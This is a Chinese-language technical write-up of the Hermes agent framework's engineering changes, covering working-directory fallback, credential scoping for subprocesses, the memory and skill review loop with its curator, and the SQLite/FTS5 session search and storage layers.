**工作目录被删掉的本地会话不再卡住**（commit id: 0ee90e）。此前包装脚本的 `cd` 失败、exit 126，每次调用都一样，重启网关才解，报错的 chmod 提示还指错方向。execute() 在构建包装前经 `_usable_cwd()` 解析有效 cwd（`tools/environments/local.py:1186`；本地环境把死目录换成 `_resolve_safe_cwd` 找到的最近可用祖先，`tools/environments/local.py:205`；沙箱不动），并在工具结果里带一次性的 `cwd_fallback` 提示，后台 spawn 也算——模型知道相对路径从此在别处解析；会话记录从下一个观测到的 pwd 愈合。这轮容错覆盖全部执行面（2026-11-18）：工作目录被删时只有终端命令跟随回退，文件工具保持严格路径、对缺失目录直接报错（commit id: e979ba）；后台会话与后台命令同样经过 `_resolve_safe_cwd` 解析启动目录（`tools/process_registry.py:1191`），回退发生时把实际用的目录写回会话（`tools/process_registry.py:1288-1289`）；沙箱里的任务删掉自己的工作目录后任务跟踪不跟着失效（commit id: 5d4f39）；Docker 执行统一从稳定的工作目录启动，长驻容器从 `/` 启动（commit id: cd664e、92d60d77f6）；`execute_code` 的每次调用把会话当前目录挡在它自己的临时目录之外（commit id: 962f88）；启动目录已删的守卫与 /context 清单共用同一份判断（commit id: 92a157）；回退发生时 cwd 标记只用于愈合记录，不发布进工具输出（commit id: 065f5a）。会话目录的记录键随后统一成一个（commit id: 7af1f62fc6）：经网关跑的聊天里，终端把会话目录记在聊天的会话键下，而 `execute_code`、文件工具、终端环境设置、中继作用域与委托 subagent 的种子却按回合的 task id（会话 id，会轮换）查找——`cd project` 之后脚本与相对路径写入仍在聊天开始的文件夹里动作，辅助 agent 也在那里启动；TUI 与桌面会话两个 id 本是同一个字符串，所以没暴露。现在记录只有一个键、在一个函数里算出：`session_cwd_key`（`tools/terminal_tool.py:276`）——有绑定会话键的回合用会话键（网关按它保存与恢复记录），否则用 task id；委托 subagent 继承父会话键（审批、完成路由都跟着它）但目录是自己的、兄弟之间共享，所以它的记录仍留在自己的 task id 下；从聊天启动的 cron 运行同理带聊天键。写记录的终端与所有读记录的工具经同一个函数解析，任何读取方都不用改。Docker 工作区绑定那处有意按 task id 播种的写入（给本地会话预置工作区）也落到聊天的记录上，但对聊天尚未绑定的会话 id 跳过——压缩会轮换 id，终端保持 `cd` 留下的目录，与之前一致（`subagents/config.py:75` 的 subagent 侧沿用）。

**kanban 完成边界上的 gh 子进程环境缩到 gh 自己的凭据**（commit id: 34e909）。此前 gh 子进程继承受理档案的整个密钥范围——multiplex 下这个边界可能执行在服务另一档案的进程里，gh 子进程就带着别人家的 provider 密钥执行完整次调用。现在按 `served_profile_child_env` 自己的契约来：保持 provider 清洗（`inherit_credentials=False`），只从目标档案自己的密钥范围补回 `GH_TOKEN` / `GITHUB_TOKEN` / `GH_CONFIG_DIR`（`hermes_cli/kanban_pr_acceptance.py:85` 的 `_gh_env`、`:78` 的键表）。边界四处补充（commit id: 21b9ed、b60a0fb8cb、1f55e6c8a5、27535b727a）：企业登录键保留、环境里的企业级 gh 登录丢弃、纯企业档案同样失败关闭到档案自有 pin、档案自己的代理与 TLS 变量保留。

**manage_connections 进了默认的工具搜索延迟清单**（commit id: 853ee4）。这个工具每个请求占 1,563 token，而按 opt-in 遥测只有约 3% 的活跃安装在某天用到它（占工具调用的 0.03%）。第一次尝试失败的原因值得记下：目录里的第一句"Connect the user to apps."没提 MCP 服务器，弱模型改走终端去装（20 次任务错 18 次）；句子把两件事都写明后，三个被测模型上延迟工具都能在任务上被即时匹配。已知代价被接受：连接任务多花 1.2 到 2.2 次模型调用，因为延迟工具在调用前要多一次描述。工具被延迟时，连接卡片与 MCP 提示保留（commit id: 60f816）。

`skill_view` 的重复视图去重修了一处失效（commit id: 34eb0d、ce32765482）。去重登记项改成 `(digest, 工具调用 id, 结果长度)` 三元组：执行器在结果写入、回合额度溢出、守卫替换为引用桩之后，按调用 id 找到登记项，若模型实际收到的内容不是那份完整结果，就删除该登记项，后续视图重新返回全文（`tools/skills_tool_dedup.py:47` 的命中、`:53` 的登记、`:59` 的 `release_replaced_skill_view`、`:75` 的按批释放，`agent/tool_executor.py:1153`、`:1241`）。守卫通知可以追加在完整结果之后：释放判定改为"收到的内容以记录的完整结果开头且长度覆盖该结果"，前缀摘要一致即保留登记项，预览与引用桩仍会释放。登记表每任务最多 200 条，靠工具调用 id 唯一性定位，压缩上下文时整体清空；代价是执行器每批结果要多做一次前缀摘要比较，任何把完整结果替换成截断内容的路径都必须显式调用释放函数。

记忆 provider 的 profile 创建钩子改用自己的宿主（commit id: 859d90）：`notify_memory_provider` 经一次性的 `transient_plugin_host()`（`hermes_cli/plugin_isolation.py:174`）加载，拥有独立的 manager 与宿主进程，退出时只卸载自己，不再清掉共享 manager 的注册或停掉正在服务该 profile 的共享宿主。每个一次性 manager 使用唯一的 scope 后缀，两个并发的钩子加载不会共享注册槽；显式 manager 加载的 provider 不占用 `@` 上下文引用前缀，前缀留给 profile 自己的共享加载（`plugins/memory/__init__.py:218`、`:446`，（commit id: 291a18）、edfc513917）。边界写在实现里：钩子里的模块级状态与共享宿主不互通，插件作者需要知道这一点。

## 记忆系统：学习循环

这是 Hermes 最值得拆开看的部分。四层叠起来，"干活→复盘→沉淀→复用"这条链才转得动：

```mermaid
flowchart TD
    WORK["主对话干活<br/>会话开始时：MEMORY.md / USER.md 的冻结快照已进系统提示词"] --> REVIEW{"触发复盘？<br/>每 N 回合（默认 10）触发记忆复盘<br/>连续 N 迭代没用技能工具触发技能复盘"}
    REVIEW -->|"触发"| FORK["fork 出临时 agent，走辅助模型通道<br/>主对话的上下文和缓存毫发无损"]
    FORK --> SAVE{"有什么值得保存？"}
    SAVE -->|"关于用户的事实"| U["memory 工具写 USER.md<br/>立即写磁盘，本轮提示词不变"]
    SAVE -->|"关于环境的事实"| M["memory 工具写 MEMORY.md<br/>一条事实只进一个文件"]
    SAVE -->|"成体系的方法"| S["skill_manage 工具创建/修改技能<br/>描述 ≤60 字符、引用自家工具名、逻辑写成脚本"]
    U --> NEXT["下次会话：新快照进入提示词，经验生效"]
    M --> NEXT
    S --> NEXT
    S -.->|"会话中途装上的技能"| DELTA["不重建提示词：<br/>缓存前缀后垫一条一次性增量提示<br/>（agent/skills_index_delta.py）"]
```

**第一层：两种记忆，一个工具。** 内置记忆就是 `~/.hermes/memories/` 下两个文件：MEMORY.md 记环境事实（工具的怪癖、项目约定、配置坑），USER.md 记用户是谁（偏好、习惯、告知过的个人信息）。会话开始时，两个文件作为冻结快照进入系统提示词；会话中途模型调用 memory 工具修改它们，修改立即写入磁盘，但本轮对话的提示词不变——改动下次会话才生效，缓存不受影响。文件有容量上限（默认 MEMORY.md 2200 字符、USER.md 1375 字符），防止无限膨胀挤掉要紧的内容。

这套"写入立即写磁盘、提示词纹丝不动"的双状态设计，理由就是主轴那笔缓存账：牺牲"记忆即时进入提示词"的实时性，换全会话的低成本。模型在工具响应里实时看到活跃副本（"已写入 X"），逻辑不出错、经济不破缓存。设计记忆系统，先回答"缓存失效的成本谁来付"，再谈架构。

**第二层：定时提醒复盘。** 光有工具，模型不会主动用。Hermes 在循环里加了计数器：每过 N 个回合（默认 10）触发一次记忆复盘；连续 N 个迭代没用过技能管理工具，就触发一次技能复盘。复盘不在主对话里做，而是 fork（分叉）出一个临时 agent，走辅助模型通道，把刚才的对话交给它审：有什么值得保存的？保存动作通过 memory 和 skill_manage 工具完成，主对话的上下文和缓存毫发无损。

复盘提示词（`agent/background_review.py`）本身值得抄。它规定了事实的去处：关于用户本人的进 USER.md，关于环境的进 MEMORY.md，一条事实只进一个文件，两处都写会把两边撑爆。它还列了**不许保存的清单**：

- 环境性的临时故障（"命令没装"这类用户自己能修的事），不是持久规则；
- 对工具的负面断言（"X 工具不能用"会变成模型此后几个月自缚手脚的借口，哪怕问题早修好了）；
- 没走通的尝试（会话结束时没找到可行方法，不许把失败过程写成"可靠工作流"存下来）；
- 推断出来的特质与被升格的一次性请求（commit id: 4a8cc6、b47fe6ecc6）：只存这段对话里有依据、能指到某条用户消息或工具结果的事实；不从话题、语气、用过的工具推断用户的水平、角色、情绪或偏好；一次性的"写短点"不升格为"用户偏好简洁"，除非用户自己标明是通用的（always、from now on、remember）或明确说了长期喜恶（I hate X、stop doing Y）——只列前三个关键词时模型把它当成必须出现的关键词表、漏掉"别到处放 emoji，我讨厌那样"；拿不准就不存（`agent/background_review.py:383-388`）。规则同时进两个记忆复盘提示词、不进技能复盘——只限定 USER.md 时，实测同一个猜测被挪进了 MEMORY.md（`tests/agent/test_memory_review_grounding.py:12-16`）；代价是每次复盘多约一百个 token。

这份负面清单防的是 AI 记忆系统最常见的两种病：记垃圾，和记错的经验。

**第三层：技能。** 记忆是零散的事实，技能是成体系的方法：一个技能是一个目录，核心是 SKILL.md（这类任务的步骤、要用的工具、顺序、坑），辅助资料放 `references/`、`templates/`、`scripts/` 子目录。技能有两个货架：`skills/` 里的内置技能默认可用，按领域分类；更重、更小众的放 `optional-skills/`，随仓库发布但默认不激活，用 `hermes skills install` 按需安装，还有一个社区技能商店（Skills Hub）可以搜索安装。货架也在收缩（commit id: 811225、f6e40b0105）：七个可选技能整个删除——notion、airtable、shopify 这些厂商已有官方 MCP 与自己的技能仓库，duckduckgo-search、searxng-search 与内置 web_search 重复，目录里已有的东西技能货架不再重复备一份。强制安装的交换目录也移出了技能发现的视野：暂存副本与被换下的旧技能树此前是技能目录的隐藏兄弟目录，Windows 上删旧树失败时，技能发现会把过期副本当成一个技能列出来；现在两者都放进目标旁边的 `.hermes-dist/` 目录（同父目录保证改名仍是原子操作），它列在 EXCLUDED_SKILL_DIRS 里。

**技能目录是指向别处的符号链接时，编辑与同步都不再破坏它。** 技能目录可能链接到别处的 checkout，批量编辑此前会破坏嵌套 symlink 或误写外部文件。现在发现并安全编辑符号链接的技能目录：批量快照与回滚保留符号链接字节、隔离回滚备份、跨 profile 加共享锁、只恢复批量写入的外部 SKILL.md 且保留其属主（`agent/skill_utils.py:654` 的词法路径优先于 symlink 解析、`:875` 的环路防护）。同步侧：`SyncEntry`（`terminal_backends/file_sync.py:60`）携带枚举时的 `skill_path` 出处，sync-back 不再从路径形状重推出处；上传时被修剪的技能树（`EXCLUDED_SKILL_DIRS`，大小写不敏感、含末段同名）从 sync-back 中排除，防止远端把宿主状态（如 `.git/config`）种回来。另有一条小规矩：各技能自带的 dev server 一律只监听回环地址（commit id: 0daf2d22b6、8183c1d69c 等）。

关键设计是渐进式展开（progressive disclosure）：平时只有技能名和一句话描述进入上下文，AI 用 `skill_view` 明确要看某个文件时才加载它，技能再多也不撑爆对话。技能的加载工具故意不设分页参数——项目认为模型读了第一页就会跳过其余的，必须读完整的技能。这个立场后来在结果 budget 上也被守住（commit id: 94773dd1df3）：skill_view 的结果此前超过单结果 10 万字符 budget、或在并行批次里被每回合 20 万 budget 挤出时，会 spill 到磁盘、在上下文里换成约 1500 字符的预览——对一份技能，预览读起来是"我拿到了技能"，规则本身却没到模型面前（两个约 100K 的内置技能都这样到过模型）；`hermes -s` 预载同一份技能却是整份进提示词。现在 skill_view 的单结果阈值放开到与 read_file 同级，也不进每回合的 spill 候选，看技能在任何界面上都是整份到达。

模型可以调 `skill_manage` 工具自己创建和修改技能，复盘提示词会推它一把："大多数会话都至少该更新一点技能，什么都不写是错过学习机会，不是中立结果。"写法有硬标准（有测试强制执行）：描述不超过 60 字符；引用 Hermes 自己的工具名而不是裸 shell 命令；可复用的逻辑写成脚本，不让模型每次现写解析器；修正错误时直接改原句，不往下追加"更正：其实……"。

**第四层：curator，技能的保洁员。** 技能会越攒越多，没人管的技能库会退化成垃圾场。curator（curator 意为策展人，`agent/curator.py`）是后台维护者：默认开启，每 7 天、且 agent 空闲 2 小时以上时检查一遍。它靠使用遥测（`tools/skill_usage.py` 记录每个技能的使用次数、被查看次数、被修改次数、最近活跃时间）自动转移状态：14 天不活跃标记 stale（过时），30 天不活跃移入 `.archive/` 归档目录。每轮执行完毕、`run.json` 与 `REPORT.md` 都写全之后，curator 触发 `post_curator_run` 钩子（`agent/curator.py:705` 的 `_notify_post_curator_run`、`:711` 走标准 lifecycle 面，`hermes_cli/plugins.py:206-208` 注册）：Python 插件与 shell 钩子都收到 `run_dir`、`run_json_path`、`report_md_path` 三个参数，返回值被忽略、回调抛错不影响 curator 轮——多档案的治理层（路由、归档覆盖、审计）可以反应，不必轮询日志目录（commit id: 8bc088）。配套四处把时序理顺：报告状态保存后才触发、shell 钩子可达且只在报告完整时触发、不重发上一轮的报告、dry-run 带标记（commit id: f7efbd、fd1cc1d1c4b、335256076ba、856e75808d1）。

三条铁律写死在代码里：只动 AI 自己创建的技能，内置和商店装的技能不碰；**永不删除，归档是最重的动作，随时可恢复**；被用户 pin（固定）的技能豁免一切自动处理。归档前先打 tar.gz 备份。LLM 参与的深度整理（合并相似技能）默认关闭，需要显式打开——确定性的状态流转先跑，昂贵的模型操作按需上。

**会话中途装上技能，也要让模型看得见，但不许动提示词。** 系统提示词里有一份逐字节复用的 `<available_skills>` 索引，模型被告知"按索引找技能"；`skills_list` 工具虽然是活的，但提示词指引模型看的是索引——于是一个会话开始后才生效的技能（Hub 安装、另一个会话里 `skill_manage` 的修改、组织同步、curator 的动作）在压缩重建提示词之前，模型根本感知不到。Hermes 对这种"存储内容已经漂移"的办法不是重建提示词（那会毁掉前缀缓存），而是在缓存前缀之后垫一条**一次性的增量提示**（`agent/skills_index_delta.py`），告诉模型索引之外多了什么——缓存照样命中，新技能照样可达。"索引必须稳定"和"世界随时在变"这两个要求，就此同时接住。

索引的每回合核对随后把代价压了下去（commit id: 46985e221c1、501a76d2ee1）。逐字节复用靠每回合把系统提示词里的技能索引与"现在重建会得到什么"对一遍，缓存命中的回合也要为此打开并哈希每个 SKILL.md、解析 100 多 KB 的磁盘快照、再走一遍配置深拷贝——只为确认索引没变。现在文件的摘要按 stat 签名复用（只在签名稳定之后的摘要才复用，同一 tick 内的重写仍然重新哈希），进程内的索引缓存记下"有没有受应用门槛约束的技能"，命中时不再读磁盘快照，focus 模式之外的分类压缩判定提前返回；frontmatter 的解析按精确内容记忆化，字节相同的 SKILL.md 只解析一次，基准里 skill_view 提速 2.78 倍、目录重扫描提速 2.14 倍，索引字节保持不变。复用本身有四条边界（commit id: f65bd680f00、0391fa2f7c9、b254c5bef30、e5b00f88caf）：摘要按扫描根各存一份、LRU 有上限且带锁，长期运行的网关切换 profile 不再攒路径串；读取失败产生的占位摘要永不入库，下一次扫描重新读文件；st_ctime 不当作变更时间的平台（Windows 的 st_ctime 是创建时间、inode 可能为 0）每轮重新哈希每个文件，等长且恢复修改时间的原位重写骗不过 POSIX 之外的签名；记忆化的描述在各调用方之间私有，列表形式的描述深拷贝后交付，显式重载时正在进行的解析不再把结果回写。

**记忆的插件化与运行时纪律。** 记忆体系是插件化的：MemoryManager 把记忆动作分发给注册好的提供者（provider），内置提供者永远在，**外部插件提供者最多同时注册一个**。理由很实际：每个提供者都会往工具清单里塞内容，塞多了撑大每次请求，还可能互相打架。它拒绝提供者的工具与核心工具重名（重名会劫持调用分发），外部提供者的记忆召回有 8 秒超时（卡住的提供者跳过，不拖死对话），所有记忆写入走一个后台工作线程串行执行（保证先后顺序、不阻塞回复），会话结束时的记忆提取严格排在会话切换之前（顺序错会把记录记到错误的会话上）。

还有一个安全细节：预取的记忆上下文包在 `<memory-context>` 标签里注入，系统会主动剥掉提供者输出里自带的这类标签和伪系统注释，流式输出时还有一个逐字符清洗器，防止标签跨块拆开漏到界面上。记忆是外部数据，不能让它伪装成系统指令。

**记忆提供方的接口在走向统一**（commit id: e09009、f02ba87b8c、6b21d0564d）。provider 的 `initialize()` 此前只拿到会话身份与平台；现在参数明确携带 `resumed`（本会话此前是否已有回合运行过）与 `message_count`（已存的条数，TUI 与桌面端可能包含尚未写盘的排队条目）（`agent/memory_provider.py:121-129` 的参数注释）——提供方因此能判断"这是一次延续还是新会话"，不必自己翻历史。分叉（fork）出的 subagent 在 `checkpoint_required` 下继承父会话的记忆提供方（commit id: f02ba8，四个调用点统一）。提供方的存储也可以整体交给插件：配置 `memory.storage: provider` 时，配置字段的读写由 provider 自己的 `read_config_fields`/`write_config_fields` 定义（`plugins/memory/config_schema.py:24-31`），加载这些字段就加载提供方本身；

新 profile 创建时提供方收到 `on_profile_created` 回调做一次初始化（`agent/memory_provider.py:238-243`）。外部记忆提供方从"能挂上来"走到了"能当主存储、能被继承、知道会话延续"。接口随后又补了一个关键参数（commit id: 7d9678 起 9处）：`on_turn_start` 新增 `previous_message`——本回合之前最后一条用户消息的原文（`agent/turn_context.py:1021` 的提取函数、`:1073` 的传入，契约 docstring 在 `agent/memory_provider.py:178-189`）。没有它，进程恢复会话后 provider 的 queue_prefetch 就缺上一回合的输入——活着的进程靠回合末尾的内存队列预取，恢复的进程只能从转写里重建。取值有一串清洗规则：跳过脚手架行与 /steer 行、剥网关时间戳前缀、从压缩载体取被包装的提问、多模态回合经 `typed_ask` 持久化戳取回（`agent/turn_context.py:186-200` 的盖戳）；

与 message 共用一套脱敏，作者标识不脱敏——脱敏作者会把同一个发来消息的人合并成一个人（`agent/memory_manager.py:636-640`）。

**cron 的静默回合不进记忆。** 此前 cron 每次触发的回复都交给记忆提供方，一个静默的 `[SILENT]` 触发会把 job 自己的指令再次存进记忆、污染检索。现在 `CronRunRetention` 在 `memory_manager.admit_turn` 入口把关（`agent/memory_cron_retention.py:40`，接入点 `agent/memory_manager.py:270`）：回复为空、带静默标记、或恰好只是回合收尾器的 no-reply 解释行，都判为未投递，一律不交给记忆提供方；cron 保留策略与解释器匹配收敛到一个模块（commit id: 8a8aaeac86、6249278024 等）。

这套体系有两个明摆着的软肋。**一是整理靠模型自觉。** 复盘提醒是低优先级动作，模型执行任务时注意力在当前请求上，看到"[85% — 1,870/2,200]"这种容量提示，大概率"嗯知道了"继续干活；真正触发整理的往往只有容量超限报错，而报错后的恢复路径很重——把全部条目倒给模型重新审一遍，一轮几千 token，模型还可能为了"快速解决问题"激进删掉其实有用的记忆。**二是扁平命名空间的天花板。** 所有记忆摊平在两个文件里，没有分类、没有标签、没有时效概念，写入即时持久但读取只认会话启动时的快照（写完本轮不生效）；容量到顶只能有损压缩，没有第二梯队。这是一套为"单用户、慢增长、CLI 场景"定制的 MVP 方案——在这个前提下它简洁可靠，换到高频写入、多用户的环境会立刻不够用。它的价值不在某种具体技术选型，而在"有界、策展式、缓存友好"三条原则本身。

**跨会话检索。** 历史会话用 SQLite 的 FTS5 全文搜索（内建中文二元分词支持）召回，再让辅助模型总结。README 里还接了 Honcho 做用户画像建模（dialectic user modeling，用对话不断修正对用户的理解）。

记忆自动加载的边界按注册边界划定（commit id: 085eb9）。清洗器找用户输入靠两条启发：最后一条 payload 页脚句子，加跳过尾部 setup-note 块——谁把 `[Skill setup note: ...]` 或页脚句子原样贴进对话，请求就被剪掉一部分或全部。网关注册它预置的精确脚手架（`agent/skill_commands.py:62` 的边界注释），清洗器在注册边界处切割，页脚启发只留给别的进程构建的回合；裸的自动加载（背后没有用户文本可清洗）直接跳过、长得像脚手架的用户文本保留（commit id: 580fb3）；自动加载的技能正文在 provider 同步前清洗（commit id: 20efa1）。well-known 技能的索引即使不在 `/.well-known/skills/` 路径下，检查与更新也照常进行（commit id: 2fc4b4）；裸的越路径 SKILL.md URL 仍归 URL 适配器处理（commit id: c1e19c 的测试固定）。

## 会话搜索：跨会话的按需回忆

文件记忆解决"少量事实永远在线"，解决不了"三个月前那次调试最后是怎么解决的"。后者的量纲完全不同：检索对象是全部历史，访问方式是按需触发。Hermes 用一个 `session_search` 工具承担这件事，设计立场一句话：**不依赖向量数据库，不依赖外部搜索服务，SQLite 一把梭。** 这条立场的两端各有一条路：

```mermaid
flowchart LR
    subgraph W["写入侧：零额外成本"]
        M1["各入口（CLI / Telegram / Discord / cron）的每条消息"] --> DB["进 SQLite state.db"]
        DB --> FTS["FTS5（SQLite 的全文检索扩展）全文索引由数据库触发器自动维护<br/>没有 embedding 推理，没有向量库写入"]
    end
    subgraph R["读取侧：检索流阈值里没有 LLM 调用（文件头注释明写 No LLM calls）"]
        Q["session_search 查询"] --> BM["BM25 打分（按词频的关键词检索）"]
        BM --> DEDUP["血缘去重：沿 parent_session_id 走到根<br/>压缩续链算同一次对话，不重复召回"]
        DEDUP --> DEG["cron 会话降级而非排除<br/>唯一命中仍可达，同时命中交互优先"]
        DEG --> HY["自适应细节：排名最前的水合完整内容<br/>其余只给预览（上限防 74K 字符单条撑爆请求，#69334）"]
    end
```

**写入零额外成本。** 所有会话（CLI、Telegram、Discord、cron）的每条消息进 SQLite 的 state.db，FTS5 全文索引由数据库触发器自动维护——没有 embedding 推理，没有向量库写入，一次普通的 SQLite 写入顺带把索引建好。这是刻意的选择：在"全文检索"和"向量检索"之间，Hermes 站了全文这边。理由是 BM25（一种按词频打分的关键词检索算法）在单用户场景被普遍低估了——用户搜自己写过的东西时，查询词和原始消息天然共享词汇表，语义泛化在这里不是助力而是负担：它会把"别的会话里讨论过类似话题"的内容也召回进来，噪声比漏召回更常见。

**会话存储层整个换了骨架**（2026-11-18）。旧的单体 `hermes_state.py`（连同 62 个分模块）拆成了两半：`persistence/core` 定义后端无关的存储接口——记录类型、错误类型、profile 作用域都从这里出（接口起点（commit id: 4a66e4），会话权威与绑定操作 516f3c3185、会话存储操作 f1fd567463）；`persistence/sqlite` 是目前的唯一后端。每个 `state.db` 文件对应一个 `StoreHolder`（`persistence/sqlite/_holder.py:233`）：一个写连接加 `BEGIN IMMEDIATE` 写事务、竞争时按随机抖动重试，配一个有上限的只读连接池，WAL 模式运行（`persistence/sqlite/_holder.py:1-3` 的模块注释）。损坏处理成了两种隔离：页 0 损坏与结构性损坏各自进隔离区，状态是粘性的，此后对这份库的打开请求直接失败而不再撞一次（`persistence/sqlite/_holder.py:354`）。会话访问统一走 `persistence_assembly` 这一个入口；`hermes_state.py` 只剩 655 行的兼容转发层，把插件指南里列为弃用的名字转发到新接口，第一次使用发一条 DeprecationWarning（`hermes_state.py:1-4`）。

这层骨架随后补了一批加固：被垃圾回收的会话库对象由回收线程收回连接引用（commit id: 355fd3、94db31f57e、12c0b148a0、6157959be7、a2b96f9e53）；写循环的守卫包住每个必经点（commit id: 46d290）；写互斥尊重写耐心值与排队使用者（commit id: 1a515b）；读池耗尽时降级到被锁的写连接并按速率记录（commit id: c2100e）；注册表关闭时释放头部确认占用的文件描述符（commit id: 7a21a2）；文件被替换后新开的句柄用新文件（commit id: 855591）；`state.db` 路径是符号链接时直接失败（commit id: 499db5）；网络文件系统上的 journal 模式策略随库携带（commit id: ac7459）。

自动剪枝（housekeeping 里分批删除旧历史的维护动作）的批间一致性随后补齐（commit id: ef201619c4e、fee006b68b5、afc98a79ac9、28ce02a32ee）：一批删除已提交、收尾被错误打断时，收尾照常完成；Ctrl-C 在清理完成之前不向上抛；删除批之间被中断的剪枝打上标记，下一次运行接着未完成的部分重来；延迟批或最终写入之后节流器保持原值，前一轮已提交全部匹配删除时，提示收集仍进下一个清理事务。

读池的容量此后有数字支撑（commit id: b71192f62c、b72d96654c、36126eb363、3edb48f8c8、6c5db27bbb）。每文件 8 个读连接的上限（`persistence/sqlite/_state/readpool.py:35`）此前没有任何用量数据；`_PathReadBudget` 现在为每个数据库文件记录池化读次数、峰值占用、等待归还（总数、最长、空手而归）与落在写连接上的读数，`read_pool_stats()`（`readpool.py:372`）汇总，有读发生时每库每分钟一条 INFO 进日志——容量定得合不合适，运行一段时间后看数字。多路复用网关一个进程服务多个 profile、每个 profile 一个 state.db，描述符成本随 profile 数增长，进程级上限 24 个读连接（`readpool.py:50`）兜底。慢搜索也不再排挤普通读：每文件一半的许可（`readpool.py:202` 的 `search_permits`）围绕消息搜索持有，只读非 WAL 句柄与已持有池化读的线程免许可防止自锁；慢搜索日志行把搜索耗时与准入等待分开计时。代价是计数与许可各多一次信号量往返，搜索可用的并发读数减半。

**全文索引的损坏随后学会只伤害它自己**（commit id: 2c0bde）。此前一次 dashboard 搜索能把整个 profile 的会话存储拖到重启才恢复——而 state.db 本身完好（quick_check 通过）。根因在 SQLite 的行为：FTS5 在一条嵌套的排序语句里求值 `ORDER BY rank`，SQLite 把那条语句的错误掩码成主语句的代码，索引损坏的 bm25 于是以 `SQLITE_CORRUPT_VTAB` 的形态直达普通读路径。现在 rank 排序读把索引级损坏圈在搜索读取之内：损坏在失败的快照上诊断、重新校正以原子方式执行（commit id: 031606），只读搜索句柄按 fail-open 处理并在校正执行后记一次日志（commit id: 86ba5a）；rank 探针遇瞬时 IOERR 重放读取而不锁存结论（commit id: 018d1f），只有瞬时 IOERR 才重试、无结论的探针按失败关闭（commit id: 8bd953），未归因的损坏挂在探针自己的 IOERR 上（commit id: 5b6696），重新校正的决定在锁下重读（commit id: 09ded6）；校正的修复让 pre-v3 发布重开过的 store 也能重新校正。同一批里还有一处打开成本：桌面端与 dashboard 的每次会话读取此前把 state.db 打开两次——管理句柄在一条全新连接上跑声明 schema 检测、读取者另开一条；现在 `open_persistence_reader` 接受 `check_drift`，检测在读连接自己身上执行，打开与翻页的中位耗时快了约三分之一（commit id: 68bb69）。

存储过程本身也细了一轮（2026-11-18）：`bind_topic` 可以把会话绑定移动到同 profile 的另一个话题，移动带比较再交换的原子检查（commit id: 13d907、0385c130ce、dfc4341a73、1a69d6d68d）；准入记录有了取某状态最新一条的读取（commit id: c44e6b、0fb0273ee8）；房间驱动的一次读取能拿到一个房间的任务摘要与全部活跃行（commit id: 0e4cf8、df18b551f6）；profile 重命名会把 API 绑定与本地策略一起移走，穿过压缩对话的重命名落在正确的会话上，轮换式手动压缩会把对话记录一并移交（commit id: d9f42a、9ab1345662、458a3f80f4）；列表预览在展示前修剪开头空白（commit id: 65cca6）。schema 推进到第 33 版，新增 `sessions.prompt_cache_clock` 列（`persistence/sqlite/_schema_ddl.py:74`），提示词缓存时钟随之改从 SQLite 侧读取（commit id: a4d402、2450bffa31、df48af627d、ab448ea16b）；回合相关的常量与辅助函数抽成了独立的 `session_rules` 包（commit id: b945f9、b4419c78ea、db427b05c9、866436dc13）。

恢复时的重放读取随后细了两层（commit id: 9903a9317cf、a141e134f17、8b08c85259d）。重放查找此前把每行包成普通 dict——丢掉了 sqlite3.Row 的 ASCII 大小写不敏感、首个匹配的取值规则：列名被改成另一种大小写的旧库在恢复时直接 KeyError，重复别名取到末个而非首个；现在只在列名忽略大小写后互异时才建行索引，索引缺的键交回 Row 自己，取值与报错逐字节一致。建索引本身逐行进行，本构建写出的行（列名唯一且精确）不再为它付费。恢复时还跳过不可能有用户行的时间区间扫描（commit id: 8b08c85259d），配套基准收进 `evals/evo_history/resume.py` 一处（commit id: 291609482c9）。

**CJK 是必须正面回答的问题。** 中文没有空格，全文索引的第一步是把连续汉字切成可检索的单元。早期的答案是 trigram 分词器（按每 3 个字符切一块），但它有个硬伤：每个查询词至少要 3 个字符才走得通索引，1-2 个字的中日韩词（"死锁""报错"这类高频词）会掉回 LIKE 全表扫描，恰好是 CJK 工作负载的主要成本。这条问题经历过一次完整的来与回。一个自研的 `cjk_unicode61` 可加载 FTS5 分词器（约 250 行、零依赖，把连续 CJK 字符切成长度重叠的双字组合）曾作为答案引入，但在 2026-11-08 被整体移除（commit id: 0a0dab，破坏性变更）：它的动态库从未随任何安装发布过，加载器恒为 False，CJK 查询早已走 trigram 与 LIKE 路线——行为没有任何变化。移除清掉的是约 40处必须保持正确的集成代码点，还有一个现实障碍：旧索引的触发器会让 sqlite3 命令行写库时报 "no such tokenizer"。旧库已建的索引在下次读写打开与健康检测时原子清理——先删三个触发器再删视图与表，SQLite 3.47 以下无法卸载分词器时直接改写 schema 表删除条目（`hermes_state_fts.py:165-178`、`:211-213`）。代价是 1-2 字的 CJK 高频词回到 LIKE 全表扫描；收益是状态库不再背着一个没人能用上的索引与它的一圈保护代码。

**检索流阈值里没有 LLM 调用。** 源码在文件头注释里明写 "**No LLM calls**"——工具分四种形态（按关键词发现、按锚点滚动浏览、整段读取、无参浏览），每种都直接返回数据库里的真实消息，一步模型调用都没有。配合的是"自适应细节"：只有排名最前的结果水合出完整内容，其余只给预览。不搞"召回后交给小模型按查询提炼摘要"是有算计的：摘要环节买来信息密度，付出的是延迟、额外成本和"摘要可能歪"的不确定性；确定性的截断与分级水合，行为可预测、成本为零，"读懂"的工作交还给本来就是干这个的主模型。

**索引结构按代登记。** 分词器换过、列加过，数据库里的 FTS 虚表定义因此有好几代；程序用一张登记表（`FTS_VTABLE_LAYOUTS`，`hermes_state_fts.py:159-177`）记住每一代的建表语句，最后一代是当前版本，前面的都算旧布局。"该不该重建"的判断只有一处（`fts_layout_drift`，`hermes_state_fts.py:208-218`），更新提示、doctor 和 optimize-storage 的降级决定都来问它；表不存在不算旧（trigram 索引本来可选、基础索引打开时会建），下一次打开就会自动重建的基础索引不算，当前代码不认识的定义也不算——降级到旧版本留下的"未来定义"不去动它。`fts_storage_version` 标记只允许写在"每张表都恰好是当前定义、源视图也一致"的库上（`fts_layout_current`，`hermes_state_fts.py:220-230`）。

